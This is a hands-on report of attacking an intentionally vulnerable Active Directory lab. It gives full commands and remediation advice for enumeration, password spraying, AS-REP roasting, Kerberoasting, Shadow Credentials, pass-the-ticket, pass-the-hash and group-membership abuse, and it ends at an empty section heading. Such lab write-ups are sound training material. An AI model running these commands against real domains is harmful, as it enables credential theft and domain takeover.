# Active Directory Security Assessment.

## 1. Lab Introduction

This project documents a hands-on security assessment of an intentionally vulnerable Active Directory environment.
The assessment focuses on identifying common Active Directory misconfigurations, investigating potential attack paths, and understanding security weaknesses and how it can be exploited
The project also explores the security impact of these vulnerabilities and the measures that can be implemented to remediate them.


## 2. Lab Environment

| Component | Details |
|---|---|
| Attacker Machine | Kali Linux |
| Domain Controller | Windows Server 2022 |
| Workstation | Windows 10 |
| Virtualization | VirtualBox |
| Domain | lab.local |
| Target IP | 192.168.1.204 |
| Lab | WaterExecution vulnerable-AD-plus |


## The main objectives were to:
- Perform Network and Active Directory Enumeration.
- Identify Exposed services and potential misconfiguration.
- Investigate weaknesses in domain accounts and authentication.
- Explore Active Directory attack techniques.
- Analyze domain relationships and privilege escalation paths.
- Understand security risks and investigate remediation methods.


## Tools used:

- Nmap
- ldapsearch
- Kerbrute
- NetExec
- Impacket
- Evil-WinRM
- Hashcat
- BloodHound
- SharpHound


## 5. Attack Path and Technical Findings

The following sections document the assessment chronologically, including the commands used, methodology, findings, security impact, and lessons learned.

### 5.1 Nmap Enumeration

#### Objective
The objective of this stage was to identify open ports and running services on the Domain Controller to understand which services were exposed and needed further investigation.

#### Tool Used:
- Nmap

#### Target:
- IP Address: 192.168.1.204
- Host: Windows Server 2022 (Domain Controller)

#### Methodology
I used nmap to scan Domain Controller and to identify accessible ports and running services.

The command used was:
```bash
nmap -sS -sV -sC -T4 -oN 01-domain-controller.nmap.txt 192.168.1.204
```
- `-sS`: Performs a TCP SYN scan. Nmap sends SYN packets to identify open ports without completing the full TCP three-way handshake.
- `-sC`: Runs Nmap's default scripts against discovered ports.
- `-sV`: Attempts to identify the versions of services running on open ports.
- `-T4`: Faster timing template.
- `192.168.1.204`: Specifies the target IP address.

#### Findings
The scan identified multiple open ports on the domain controller, indicating that several network services were accessible

One of the identified open ports was:

| Port | Service | Observation |
|---|---|---|
|53 |DNS |DNS Service accessible  |
|88  |Kerberos  |Kerberos authentication service accessible  |
|135  |MSRPC |Windows RPC service accessible  |
|139 |NETBIOS  |Netbios service accessible  |
|389 | LDAP |Active Directory service accessible  |
|445 | SMB  |Windows file-sharing service accessible |
|464 |Kerberos Password |Kerberos Password service accessible  |
|593 |RPC over HTTP|RPC over HTTP service accessible  |
|636 |LDAPS  |TCP connection reported as wrapped  |
|3268 |Global Catalog LDAP |Active Directory Global Catalog accessible  |
|3269  |Global Catalog LDAPs  |TCP connection reported as wrapped  |
|5985  |WinRM  |Windows Remote Management service accessible  |

## Security Observations

LDAP (389):

The LDAP service was accessible, allowing directory queries to be investigated. This is particularly relevant when identifying domain users, groups, and other Active Directory objects.

Kerberos (88):

The Kerberos authentication service was accessible. This is relevant when investigating domain authentication mechanisms and potential Kerberos-related weaknesses.

SMB (445):

The SMB service was accessible. Nmap reported that SMB signing was enabled and required. This is a positive security control that helps protect SMB communications against certain tampering and relay attacks.

WinRM (5985):

The Windows Remote Management service was listening on port 5985. This provides remote management functionality and will be relevant when investigating the initial access obtained during the assessment.

An open port does not automatically indicate a vulnerability. Further investigation is required to determine whether a service is misconfigured or exposed to security risks.

#### Evidence

The original Nmap scan output is stored at:

Evidence/Command-Output/01-domain-controller.nmap.txt

### 5.2 LDAP Enumeration

#### Objective

Identify domain accounts and investigate information exposed through anonymous LDAP queries.

#### Tool Used

ldapsearch

#### Methodology

I began by performing an anonymous LDAP query to identify the Base Distinguished Name (Base DN) of the directory.
~~~
ldapsearch -x -H ldap://192.168.1.204 -s base
~~~
After identifying the domain naming context (DC=lab,DC=local), I queried Active Directory to retrieve domain account names.
~~~
ldapsearch -x -H ldap://192.168.1.204 -b "DC=lab,DC=local" "(objectClass=person)" sAMAccountName
~~~
I then extracted the account names into a separate file for further enumeration.
~~~
ldapsearch -x -H ldap://192.168.1.204 -b "DC=lab,DC=local" "(objectClass=person)" sAMAccountName | awk '/^sAMAccountName:/ {print $2}' > users.txt
~~~
Finally, I investigated account descriptions to identify additional information exposed through the directory.
~~~
ldapsearch -x -H ldap://192.168.1.204 -b "DC=lab,DC=local" | grep -i description
~~~
#### Findings:

- Successfully identified the domain naming context through an anonymous LDAP query.
- Retrieved domain account names from Active Directory.
- Discovered additional usernames and password-related information in account descriptions.
- Identified domain-related notes that provided further information about the environment.

Collected information that was later used during SMB password-spraying attempts.

Actual passwords and sensitive credentials have been excluded from this report.

#### Security Implications

Anonymous LDAP access exposed information about domain accounts and their descriptions.

Storing password-related information in account descriptions can expose credentials to unauthorized users who can query those attributes.

#### Evidence

Command Output:

Evidence/Command-Output/02-ldap-base-dn.txt

Evidence/Command-Output/03-ldap-users.txt

Evidence/Command-Output/04-ldap-descriptions.txt

#### Screenshots:

Evidence/Screenshots/03-LDAP-Enumeration/

### 5.3 Username Enumeration

#### Objective

Identify valid domain accounts using the usernames collected during LDAP enumeration.

#### Tool Used

Kerbrute

#### Methodology

After collecting domain usernames through LDAP enumeration, I used Kerbrute to validate which usernames existed in the domain.

#### The command used was:
~~~
kerbrute userenum -d lab.local --dc 192.168.1.204 users.txt > 05-kerbrute-valid-users.txt
~~~
userenum: Performs username enumeration.

-d lab.local: Specifies the target domain.

--dc 192.168.1.204: Specifies the Domain Controller.

users.txt: Supplies the list of usernames obtained during LDAP enumeration.

> 05-kerbrute-valid-users.txt : Redirects the results into a file for later use.

#### Findings:

Kerbrute was used to identify valid domain usernames from the collected username list.

The resulting username list was retained for subsequent authentication testing, including SMB password-spraying attempts.

#### Security Implications

Username enumeration can help an attacker identify valid domain accounts, reducing uncertainty during subsequent authentication attacks.

#### Evidence:

Evidence/Command-Output/05-kerbrute-valid-users.txt

Evidence/Screenshots/04-Account-Enumeration/

### 5.4 Password Spraying

#### Objective

Test whether weak or default passwords could be used to authenticate to domain accounts over SMB.

#### Tool Used
    
  NetExec

#### Methodology:

After identifying valid domain usernames through Kerbrute, I used NetExec to perform SMB password-spraying attempts against the Domain Controller.

Candidate passwords discovered during LDAP description enumeration were tested against the collected username list.

1. Password spraying command:
```
nxc smb 192.168.1.204 -u validusers.txt -p '<REDACTED>' --continue-on-success
```
2. Changing the account password:

One account was flagged as requiring a password change. I used NetExec's change-password module to update its password.
```
nxc smb 192.168.1.204 -u analise.lari -p '<OLD_PASSWORD>' -M change-password -o NEWPASS='<NEW_PASSWORD>'
```
3. Verifying the updated credentials:
```
nxc smb 192.168.1.204 -u analise.lari -p '<NEW_PASSWORD>'
```
#### Command Explanation

  nxc smb: Uses NetExec to interact with SMB.

  -u: Specifies the username or username list.

  -p: Specifies the password or password list.

  --continue-on-success: Continues testing after successful authentication.
  
  -M: Selects the module to execute.

  - change-password: Loads NetExec's password-change module.
  
  -o: Passes options to the selected NetExec module.

  - NEWPASS=: Specifies the new password for the account.

#### Findings:

   Successfully identified valid credentials through SMB authentication testing.

   One account required a password change before normal authentication could proceed.

   Successfully changed the account password and verified authentication using the updated credentials.

   The account was subsequently used to investigate remote access through Evil-WinRM.

#### Security Implications

Weak and default passwords can allow unauthorized authentication to domain accounts.

Storing password-related information in LDAP descriptions makes credential discovery easier and increases the risk of domain compromise.

#### Remediation:

   Never store passwords in Active Directory descriptions.

   Reset exposed and default passwords.

   Enforce strong, unique passwords.

   Monitor repeated authentication failures.

   Review account password policies and account lifecycle procedures.

### 5.5 AS-REP Roasting

#### Objective

Identify domain accounts that do not require Kerberos pre-authentication and determine whether their AS-REP hashes can be recovered through offline password cracking.

#### Tools Used:

Impacket (GetNPUsers.py)

Hashcat

#### Methodology

After validating domain usernames, I used Impacket's GetNPUsers.py to identify accounts that did not require Kerberos pre-authentication.

1. Requesting AS-REP hashes:
```
GetNPUsers.py lab.local/ -dc-ip 192.168.1.204 -usersfile validusers.txt -format hashcat -no-pass -o hashes.txt
```
2. Cracking the captured hashes:

I used Hashcat with the RockYou wordlist to attempt offline password recovery.
```
hashcat -m 18200 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
```
3. Displaying recovered passwords:
```
hashcat -m 18200 hashes.txt --show
```
Command Explanation

GetNPUsers.py: Identifies accounts vulnerable to AS-REP Roasting.

-dc-ip: Specifies the Domain Controller.

-usersfile: Supplies the valid username list.

-format hashcat: Outputs hashes in Hashcat format.

-no-pass: Requests AS-REP responses without providing a password.

-o hashes.txt: Saves captured hashes to a file.

-m 18200: Selects Hashcat's AS-REP etype 23 mode.

-a 0: Uses a dictionary attack.

--show: Displays previously recovered passwords.

#### Findings

Identified accounts that did not require Kerberos pre-authentication.

Successfully captured AS-REP hashes.

Recovered passwords for two domain accounts using Hashcat and the RockYou wordlist.

Demonstrated that weak account passwords could be recovered offline without repeatedly authenticating against the Domain Controller.

Security Implications

Accounts configured without Kerberos pre-authentication can expose AS-REP responses to offline password cracking.

Weak passwords increase the likelihood of successful recovery, potentially allowing unauthorized access to domain accounts.

#### Remediation

Enable Kerberos pre-authentication for domain accounts.

Audit accounts with the DONT_REQUIRE_PREAUTH setting.

Enforce strong, unique passwords.

Monitor for suspicious Kerberos AS-REQ activity.

Reset passwords for accounts whose credentials may have been exposed.

### 5.6 Initial Access - Evil-WinRM

#### Objective

Establish remote access to the Windows Domain Controller using the valid domain credentials obtained during the password-spraying stage.

#### Tools Used:

Evil-WinRM

#### Methodology

After changing the password for analise.lari, I attempted to authenticate to the Domain Controller through Windows Remote Management (WinRM).

1. Establishing a remote session:
```
evil-winrm -i 192.168.1.204 -u analise.lari -p '<REDACTED>'
```
Command Explanation

evil-winrm: Launches the Evil-WinRM client.

-i: Specifies the target IP address.

-u: Specifies the username used for authentication.

-p: Supplies the account password.

#### Findings

Successfully authenticated using the analise.lari domain account.

Established a remote PowerShell session with the Domain Controller.

Confirmed that the discovered credentials could be used to obtain remote access.

#### Security Implications

Weak account security and exposed credentials can allow unauthorized users to obtain remote access to domain systems when WinRM is accessible and the account is authorized to use it.

#### Remediation

Enforce strong, unique passwords.

Remove exposed credentials from Active Directory attributes and descriptions.

Restrict WinRM access to authorized administrative systems and users.

Monitor successful and failed WinRM authentication attempts.

Apply least-privilege permissions to domain accounts.

### 5.7 Post-Access Enumeration

#### Objective

Identify the privileges and group memberships associated with the compromised domain account after establishing remote access.

#### Tools Used:

Evil-WinRM

Windows PowerShell

#### Methodology

After successfully connecting to the Domain Controller using analise.lari, I performed basic enumeration to understand the current security context.

1. Identify the current user:
```
whoami
```
2. Enumerate group memberships:
```
whoami /groups
```
3. Enumerate assigned privileges:
```
whoami /priv
```
#### Findings

Confirmed the identity of the authenticated account.

Identified its security group memberships.

Reviewed the privileges assigned to its current security token.

#### Security Implications

Post-access enumeration helps identify the permissions available to a compromised account and potential opportunities for further access or privilege escalation.

#### Remediation

Apply the principle of least privilege to domain accounts.

Restrict administrative access to authorized users.

Regularly review user group memberships and assigned privileges.

Monitor suspicious remote logons and PowerShell activity.

Restrict WinRM access to trusted administrative systems and authorized users.

### 5.8 BloodHound Analysis

#### Objective

Analyze Active Directory relationships and permissions to identify potential privilege-escalation paths.

#### Tools Used

- SharpHound.exe

- BloodHound Community Edition

- Evil-WinRM

#### Methodology

After obtaining initial access as analise.lari, I uploaded SharpHound.exe to the Domain Controller through Evil-WinRM.

I executed SharpHound to collect Active Directory information.

#### The command used was:
```
.\SharpHound.exe
```

After collection, SharpHound generated a ZIP file containing the results.

I downloaded the ZIP file through the Evil-WinRM session:
```
download <ZIP_FILENAME>
```
I then exited the session and imported the downloaded ZIP file into BloodHound Community Edition for analysis.

#### Findings

- Successfully collected and imported Active Directory data.
- Identified accounts with potentially excessive permissions, including GenericAll and GenericWrite.
- Identified a potential attack path from analise.lari toward Domain Admins.
- Observed additional relationships involving service accounts, including exchange_svc.

The BloodHound path indicates potential privilege escalation; it does not confirm that every step was successfully exploited.

#### Security Implications

Excessive permissions and misconfigured access-control entries can allow attackers to escalate privileges and potentially compromise the domain.

#### Evidence

#### Screenshots:

 Evidence/Screenshots/07-BloodHound/01-sharphound-upload.png

 Evidence/Screenshots/07-BloodHound/02-sharphound-collection.png

 Evidence/Screenshots/07-BloodHound/03-bloodhound-domain-overview.png

 Evidence/Screenshots/07-BloodHound/04-analise-to-domain-admins.png

Note: Windows real-time protection was temporarily disabled in the isolated lab because it interfered with SharpHound collection. It should be re-enabled after testing.

### 5.9 Kerberoasting

#### Objective

Identify service accounts associated with Service Principal Names (SPNs), request Kerberos service tickets, and assess whether their passwords can be recovered through offline password cracking.

#### Tools Used:

Impacket (GetUserSPNs.py)

Hashcat

#### Methodology

After obtaining access as analise.lari, I investigated Kerberos service accounts and targeted exchange_svc for Kerberoasting.

Requesting a TGS ticket for exchange_svc:

GetUserSPNs.py lab.local/analise.lari -dc-ip 192.168.1.204 -request-user exchange_svc -outputfile exchange_svc.hash

The command requested a Kerberos service ticket for the specified account. The resulting ticket material was obtained in $krb5tgs$23$ format.

I used Hashcat with the RockYou wordlist to perform offline password cracking against the obtained hash.

hashcat -m 13100 -a 0 exchange_svc.hash /usr/share/wordlists/rockyou.txt

Successfully recovered the password for exchange_svc.

#### Command Explanation

GetUserSPNs.py: Impacket tool used to enumerate SPNs and request service tickets.

lab.local/analise.lari: Specifies the domain and account used for authentication.

-dc-ip 192.168.1.204: Specifies the Domain Controller IP address.

-request-user exchange_svc: Requests a service ticket for the specified account, in this case exchange_svc, rather than requesting tickets for every account with an SPN.

-outputfile exchange_svc.hash: Saves the retrieved ticket hash to the specified file.

-m 13100: Selects Hashcat's Kerberos 5 TGS-REP etype 23 (RC4) hash mode.

-a 0: Uses a straight dictionary attack.

exchange_svc.hash: File containing the extracted Kerberos ticket hash.

/usr/share/wordlists/rockyou.txt: Wordlist used for the cracking attempt.

#### Findings

Successfully requested a Kerberos TGS ticket for exchange_svc.

Obtained ticket material in $krb5tgs$23$ format.

Identified exchange_svc as a member of the IT Helpdesk group.

Successfully recovered the exchange_svc password through offline cracking using Hashcat.

Identified the compromised service account as a potential starting point for further Active Directory privilege investigation.

#### Security Impact

Weak service-account passwords can allow attackers to recover credentials through offline Kerberos ticket cracking.

Compromised service accounts may provide access to additional domain resources and potentially expose privilege-escalation opportunities depending on their permissions.

#### Evidence

Command Output:

Evidence/Command-Output/06-getuserspns-exchange-svc.txt – Sanitized TGS request output.

Evidence/Command-Output/07-hashcat-exchange-svc.txt – Sanitized Hashcat output showing successful password recovery.

#### Screenshots:

Evidence/Screenshots/09-Kerberoasting/01-getuserspns-exchange_svc.png – TGS request output.

Evidence/Screenshots/09-Kerberoasting/02-hashcat-exchange-svc.png – Successful Hashcat cracking result.

#### Security Recommendations

Use strong, unique service-account passwords.

Prefer Group Managed Service Accounts (gMSA) where appropriate.

Avoid assigning excessive privileges to service accounts.

Regularly audit SPNs and service-account permissions.

### 5.10 ACL / ACE Investigation

#### Objective

Investigate Active Directory access control permissions to identify misconfigured ACLs and potential privilege-escalation paths.

#### Tools Used

BloodHound

SharpHound

NetExec

Evil-WinRM

#### Methodology

After collecting and importing the domain data into BloodHound, I investigated relationships between domain users, groups, and objects.

I focused on identifying dangerous permissions, including GenericAll, GenericWrite, and WriteOwner, that could allow an account to modify other Active Directory objects.

One of the identified attack paths involved:

analise.lari → Hortense.Rachele → Aubrie.Laurena

#### Exploiting GenericAll – Password Reset

BloodHound identified that analise.lari had GenericAll permissions over Hortense.Rachele.

I used this permission to reset Hortense.Rachele's password through NetExec's change-password module. The password-reset command and its explanation are documented in Section 5.4.

After successfully resetting the password, I authenticated as Hortense.Rachele through Evil-WinRM.

#### Investigating the Next ACL Relationship

After gaining access as Hortense.Rachele, I investigated its permissions over Aubrie.Laurena.

BloodHound identified another GenericAll relationship between these accounts. I used this permission during the subsequent Shadow Credentials investigation.

#### Findings

Identified multiple misconfigured ACL relationships.

Confirmed GenericAll permissions from analise.lari over Hortense.Rachele.

Successfully reset Hortense.Rachele's password using NetExec.

Successfully authenticated as Hortense.Rachele.

Identified GenericAll permissions from Hortense.Rachele over Aubrie.Laurena.

Identified additional GenericAll and WriteOwner relationships leading toward higher-privileged domain objects.

#### Security Impact

Excessive Active Directory permissions can allow compromised accounts to modify other users and domain objects.

An attacker who compromises an account with GenericAll permissions may be able to reset another user's password, take control of that account, and use its permissions to continue moving through the domain.

#### Remediation

Apply the principle of least privilege.

Regularly audit Active Directory ACLs and ACEs.

Remove unnecessary GenericAll and GenericWrite permissions.

Review WriteOwner permissions and group memberships.

Monitor password resets and changes to sensitive Active Directory objects.

### 5.11 Shadow Credentials

#### Objective

Exploit excessive permissions over an Active Directory account by modifying its msDS-KeyCredentialLink attribute and authenticating through a generated certificate.

#### Tools Used

PowerShell

PyWhisker

PKINITtools

Impacket

#### Methodology

After authenticating as Hortense.Rachele, I checked whether the target account, Aubrie.Laurena, already had any Key Credentials configured:
```
Get-ADUser Aubrie.Laurena -Properties msDS-KeyCredentialLink |
Select-Object Name, SamAccountName, msDS-KeyCredentialLink
```
#### Command breakdown:

Get-ADUser – Retrieves information about an Active Directory user.

-Properties msDS-KeyCredentialLink – Requests the Key Credential attribute.

Select-Object – Displays the selected properties.

Name – Displays the user's name.

SamAccountName – Displays the user's logon account name.

msDS-KeyCredentialLink – Displays the registered Key Credentials.

The attribute was initially empty.

Since Hortense.Rachele had GenericAll permissions over Aubrie.Laurena, I used PyWhisker to add a new Key Credential:
```
pywhisker.py -d lab.local -u hortense.rachele -p <PASSWORD> --target aubrie.laurena --action add --dc-ip 192.168.1.204
```
#### Command breakdown:

-d lab.local – Specifies the Active Directory domain.

-u hortense.rachele – Specifies the account used for authentication.

-p – Supplies the account password.

--target aubrie.laurena – Specifies the account whose Key Credential attribute will be modified.

--action add – Adds a new Key Credential.

--dc-ip 192.168.1.204 – Specifies the Domain Controller's IP address.

PyWhisker successfully generated a certificate, created a Key Credential, updated the target's msDS-KeyCredentialLink attribute, and exported a PFX file containing the corresponding private key.


#### Domain Controller Certificate Setup

During the initial PKINIT investigation, authentication failed with the following error:

`KDC_ERR_PADATA_TYPE_NOSUPP`

I investigated the Domain Controller's certificate configuration to determine why certificate-based Kerberos authentication was not working.

Checking Active Directory Certificate Services

I first checked whether the AD CS Certificate Authority role was installed:

```powershell
Get-WindowsFeature ADCS*
```

The Certificate Authority feature was available but was not yet installed.

I installed the AD CS Certificate Authority role using:

```powershell
Install-WindowsFeature ADCS-Cert-Authority -IncludeManagementTools
```

#### Configuring the Certificate Authority

I configured an Enterprise Root CA named `LAB-DC-CA`:

```powershell
Install-AdcsCertificationAuthority -CAType EnterpriseRootCA -CACommonName "LAB-DC-CA" -KeyLength 2048 -HashAlgorithmName SHA256 -ValidityPeriod Years -ValidityPeriodUnits 5 -Force
```

This configured the Enterprise Root Certificate Authority on the Domain Controller.

#### Verifying the Certificate Authority

I checked whether the Certificate Authority was reachable:

```powershell
certutil -config - -ping
```

I also inspected the Local Computer's Personal certificate store:

```powershell
Get-ChildItem Cert:\LocalMachine\My |
Format-List Subject, Issuer, Thumbprint, NotAfter
```

#### Checking Certificate Template Permissions

Before requesting the certificate, I checked the permissions associated with the **Kerberos Authentication** certificate template.

I noticed that the **Autoenroll** permission was enabled. I did not modify any permissions or change the existing template configuration.

#### Requesting the Kerberos Authentication Certificate

I opened the Local Computer Certificate Manager:

```powershell
certlm.msc
```

I navigated to:

`Personal → Certificates → All Tasks → Request New Certificate`

I selected the **Kerberos Authentication** certificate template and completed the enrollment process.

The enrollment succeeded, and the certificate was issued to the Domain Controller.

The certificate was enrolled on the Domain Controller and was not downloaded to Kali Linux.

This completed the server-side certificate setup, allowing me to continue testing certificate-based Kerberos authentication through PKINIT.


#### PKINIT Authentication

Next, I used PKINITtools to authenticate as Aubrie.Laurena using the generated certificate:
```
python3 gettgtpkinit.py -cert-pfx /home/certifiednga/pywhisker/07bD06ml.pfx -pfx-pass <PFX_PASSWORD> -dc-ip 192.168.1.204 lab.local/aubrie.laurena ccache
```
#### Command breakdown:

python3 gettgtpkinit.py – Runs the PKINIT TGT-requesting script.

-cert-pfx – Specifies the generated PFX certificate file.

-pfx-pass – Supplies the PFX file's password.

-dc-ip – Specifies the Domain Controller's IP address.

lab.local/aubrie.laurena – Specifies the domain and target account.

ccache – Specifies the output file used to store the obtained Kerberos credential cache.

The authentication succeeded and a TGT was obtained.

I then used PKINITtools' getnthash.py to retrieve Aubrie.Laurena's NT hash using the authentication key material obtained during PKINIT.

#### Findings

Confirmed that Aubrie.Laurena initially had an empty msDS-KeyCredentialLink attribute.

Successfully added a Key Credential using PyWhisker.

Generated a certificate and exported a PFX file.

Successfully authenticated using PKINIT.

Obtained a TGT for Aubrie.Laurena without using the account's plaintext password.

Successfully retrieved Aubrie.Laurena's NT hash.

#### Security Impact

An attacker with sufficient permissions to modify an account's msDS-KeyCredentialLink attribute may add an alternative authentication key and authenticate as that account without knowing its plaintext password.

This can lead to account compromise and further privilege escalation depending on the targeted account's permissions.

#### Remediation

Audit permissions over msDS-KeyCredentialLink.

Monitor unexpected changes to the attribute.

Investigate and remove unauthorized Key Credentials.

Restrict excessive ACL permissions.

Protect privileged accounts and their authentication methods.

#### Evidence

#### Screenshots:

Evidence/Screenshots/11-Shadow-Credentials/01-aubrie-keycredential-verification.png

### 5.12 Kerberos Authentication (TGT / Pass-the-Ticket)

#### Objective

Understand Kerberos ticket authentication and demonstrate how an obtained TGT can be reused to authenticate to remote Windows services without entering the account's plaintext password.

#### Tools Used

Impacket

PKINITtools

Kerberos

Evil-WinRM

Kali Linux

#### Methodology

After obtaining Aubrie.Laurena's TGT through PKINIT, I used klist to inspect the Kerberos ticket:
```
klist
```
#### Command explanation:

klist – Displays the Kerberos tickets currently stored in the selected credential cache, including their principals and validity information.

The TGT was stored in a Kerberos credential cache file named ccache.

I selected this cache using the KRB5CCNAME environment variable:
```
export KRB5CCNAME=./ccache
```
#### Command explanation:

export – Sets an environment variable for the current shell and its child processes.

KRB5CCNAME – Specifies which Kerberos credential cache should be used.

./ccache – Points to the TGT cache file in the current directory.

#### Configuring Kerberos

To allow Kali to communicate with the domain's Kerberos Key Distribution Center, I configured /etc/krb5.conf:
```
[libdefaults]
    default_realm = LAB.LOCAL
    dns_lookup_realm = false
    dns_lookup_kdc = false
    rdns = false
    forwardable = true

[realms]
    LAB.LOCAL = {
        kdc = 192.168.1.204
        admin_server = 192.168.1.204
    }

[domain_realm]
    .lab.local = LAB.LOCAL
    lab.local = LAB.LOCAL
```
This configuration specifies the default Kerberos realm and identifies the Domain Controller as the KDC.

I also added the Domain Controller's hostname and IP address to /etc/hosts:
```
192.168.1.204 WIN-Q659KV937IK.lab.local WIN-Q659KV937IK
```
This ensured that the Domain Controller's hostname could resolve correctly. Kerberos service authentication relies on matching service names and SPNs, making hostname resolution important.

#### Requesting a Service Ticket

I then requested a service ticket for the HTTP SPN using Impacket's getST.py:
```
getST.py -spn http_svc/httpserver.lab.local -k -no-pass -dc-ip 192.168.1.204 lab.local/aubrie.laurena
```
#### Command breakdown:

getST.py – Requests a Kerberos service ticket.

-spn http_svc/httpserver.lab.local – Specifies the Service Principal Name for which the ticket is requested.

-k – Uses Kerberos authentication.

-no-pass – Does not prompt for a password.

-dc-ip – Specifies the Domain Controller's IP address.

lab.local/aubrie.laurena – Specifies the domain and account.

I verified the resulting service ticket using:
```
KRB5CCNAME=./<SERVICE_TICKET_FILENAME> klist
```
This temporarily selects the service-ticket cache for the klist command.

#### Kerberos Authentication with Evil-WinRM

Finally, I used the existing TGT cache to authenticate to the Domain Controller through Evil-WinRM:
```
evil-winrm -i WIN-Q659KV937IK.lab.local -r LAB.LOCAL
```
#### Command breakdown:

evil-winrm – Starts the Evil-WinRM client.

-i – Specifies the target machine's hostname.

-r LAB.LOCAL – Specifies the Kerberos realm to use.

The connection succeeded and established a remote PowerShell session without requiring Aubrie.Laurena's plaintext password.

#### Findings

Successfully obtained and inspected a TGT.

Configured Kali Linux for the LAB.LOCAL Kerberos realm.

Configured hostname resolution for the Domain Controller.

Successfully requested and verified a service ticket.

Successfully authenticated to Evil-WinRM using the Kerberos ticket cache.

#### Security Impact

An attacker who obtains a valid TGT may be able to request service tickets and authenticate to services accessible to the compromised account.

Compromised Kerberos tickets can therefore provide access without requiring the account's plaintext password.

#### Remediation

Protect Kerberos tickets and credential cache files from unauthorized access.

Monitor unusual TGT and service-ticket requests.

Restrict access to privileged accounts.

Investigate suspicious Kerberos authentication activity.

Protect systems against credential theft.

Apply appropriate Kerberos ticket lifetime and renewal policies.

#### Evidence

#### Screenshots:

Evidence/Screenshots/12-Kerberos-Authentication/01-aubrie-tgt-cache.png

Evidence/Screenshots/12-Kerberos-Authentication/02-kerberos-winrm-authentication.png

### Arly Petronille — Kerberos Authentication

After obtaining Arly Petronille's TGT through PKINIT, I repeated the Kerberos authentication process using her credential cache.

#### 1. Inspecting Arly's TGT

I used `klist` to inspect the ticket stored in Arly's credential cache:

```bash
klist
```

This displayed the Kerberos ticket information associated with Arly's account.

#### 2. Selecting Arly's Credential Cache

I selected Arly's cache using the KRB5CCNAME environment variable:

```bash
export KRB5CCNAME=./arly.ccache
```

This instructed Kerberos-aware applications to use Arly's credential cache instead of Aubrie's.

#### 3. Authenticating through Evil-WinRM

I initiated a Kerberos-authenticated Evil-WinRM session:

```bash
evil-winrm -i WIN-Q659KV937IK.lab.local -r LAB.LOCAL
```

The connection succeeded, establishing a remote PowerShell session as Arly Petronille without entering her plaintext password.

#### 4. Verifying the Authenticated Account

After connecting, I verified the account and inspected its security context:

```powershell
whoami
hostname
whoami /groups
whoami /priv
```

#### Command explanations

- `whoami` — Displays the currently authenticated account.
- `hostname` — Displays the name of the connected computer.
- `whoami /groups` — Displays the security groups associated with the current logon token.
- `whoami /priv` — Displays the privileges assigned to the current logon token.

#### Findings

- Successfully obtained and inspected Arly Petronille's TGT.
- Successfully authenticated to Evil-WinRM using Arly's Kerberos credential cache.
- Verified Arly's authenticated identity.
- Inspected Arly's group memberships and assigned privileges.

#### Evidence

#### Screenshots:

- `Evidence/Screenshots/12-Kerberos-Authentication/03-arly-tgt-cache.png`
- `Evidence/Screenshots/12-Kerberos-Authentication/04-arly-kerberos-authentication.png`
- `Evidence/Screenshots/12-Kerberos-Authentication/05-arly-groups-and-privileges.png`

### 5.13 Pass-the-Hash

#### Objective

Demonstrate how an attacker can authenticate to a Windows system using an account's NT hash instead of its plaintext password.

#### Tools Used

- Evil-WinRM
- NTLM
- Kali Linux

#### Methodology

After obtaining Aubrie.Laurena's NT hash through the Shadow Credentials attack documented in Section 5.11, I used Evil-WinRM to authenticate to the Domain Controller through Pass-the-Hash.

The following command was used:

```bash
evil-winrm -i 192.168.1.204 -u aubrie.laurena -H '<NT_HASH>'
```

#### Command breakdown:

- `evil-winrm` – Starts the Evil-WinRM client and allows remote PowerShell access through Windows Remote Management.
- `-i 192.168.1.204` – Specifies the IP address of the target Domain Controller.
- `-u aubrie.laurena` – Specifies the account used for authentication.
- `-H '<NT_HASH>'` – Supplies the account's NT hash for Pass-the-Hash authentication instead of a plaintext password.

After executing the command, Evil-WinRM successfully established a remote session using Aubrie.Laurena's NT hash.

I verified the authenticated identity inside the session using:

```powershell
whoami
```

I also identified the target machine using:

```powershell
hostname
```

#### Findings

- Successfully obtained Aubrie.Laurena's NT hash through the Shadow Credentials attack.
- Successfully authenticated to the Domain Controller using Pass-the-Hash.
- Established a remote Evil-WinRM session without entering the account's plaintext password.
- Confirmed the authenticated Windows identity and target hostname.

#### Security Impact

If an attacker obtains an account's NT hash, they may be able to authenticate to services that support NTLM authentication without knowing the account's plaintext password.

This can allow unauthorized remote access and potential privilege escalation, depending on the compromised account's permissions and the services available.

#### Remediation

- Restrict and reduce the use of NTLM authentication where possible.
- Enable and enforce appropriate protections for NTLM authentication.
- Protect credential material and prevent unauthorized access to NT hashes.
- Apply the principle of least privilege to domain accounts.
- Monitor suspicious NTLM authentication attempts and remote logons.
- Rotate credentials and investigate accounts whose hashes may have been compromised.
- Restrict WinRM access to authorized administrative systems.

#### Evidence

#### Screenshots:

Evidence/Screenshots/13-Pass-the-Hash/01-aubrie-pth-authentication.png

### 5.14 Active Directory Group Membership Modification

#### Objective

Understand how delegated permissions over an Active Directory group can allow an account to modify group membership and potentially gain additional access through inherited group permissions.

#### Tools Used

Samba net rpc

Evil-WinRM

Active Directory PowerShell Module

Kali Linux

Windows Server 2022

#### Methodology

#### Identifying the Group Permission

During my BloodHound investigation, I identified that arly.petronille had GenericAll permissions over the Senior management group.

This indicated that the account had extensive control over the target group.

#### Modifying Group Membership from Kali Linux

I used Samba's net rpc utility to submit a group-membership modification request to the Domain Controller.

The command executed used the following syntax and arguments:

```bash
net rpc group addmem "senior management" "arly.petronille" -U lab.local/arly.petronille%[REDACTED] --pw-nt-hash -S 192.168.1.204
```

#### Command breakdown:

net rpc – Uses Samba's RPC functionality to communicate with Windows services.

group addmem – Specifies the group-membership modification operation.

"senior management" – Specifies the target Active Directory group.

"arly.petronille" – Specifies the account being added.

-U – Supplies the authentication identity and credential.

lab.local – Specifies the Active Directory domain.

--pw-nt-hash – Indicates that the supplied credential is an NT hash rather than a plaintext password.

-S 192.168.1.204 – Specifies the Domain Controller.

The command returned without displaying an error or confirmation message, so I proceeded to verify the change from Windows.

#### Verifying Group Membership with Evil-WinRM

From my existing Evil-WinRM session, I executed:

```powershell
Get-ADGroupMember -Identity "Senior management"
```

#### Command explanation:

Get-ADGroupMember – Retrieves the members of an Active Directory group.

-Identity – Specifies the group to query.

"Senior management" – Identifies the target group.

The output displayed the group's members, including Arly Petronille:

```text
name           : Arly Petronille
SamAccountName : arly.petronille
```

This independently confirmed that the membership modification was successful.

#### Findings

Identified the GenericAll permission relationship between Arly Petronille and the Senior management group.

Successfully submitted a group-membership modification request through Samba RPC.

Verified the resulting membership through Active Directory PowerShell.

Confirmed that arly.petronille became a member of Senior management.

#### Security Impact

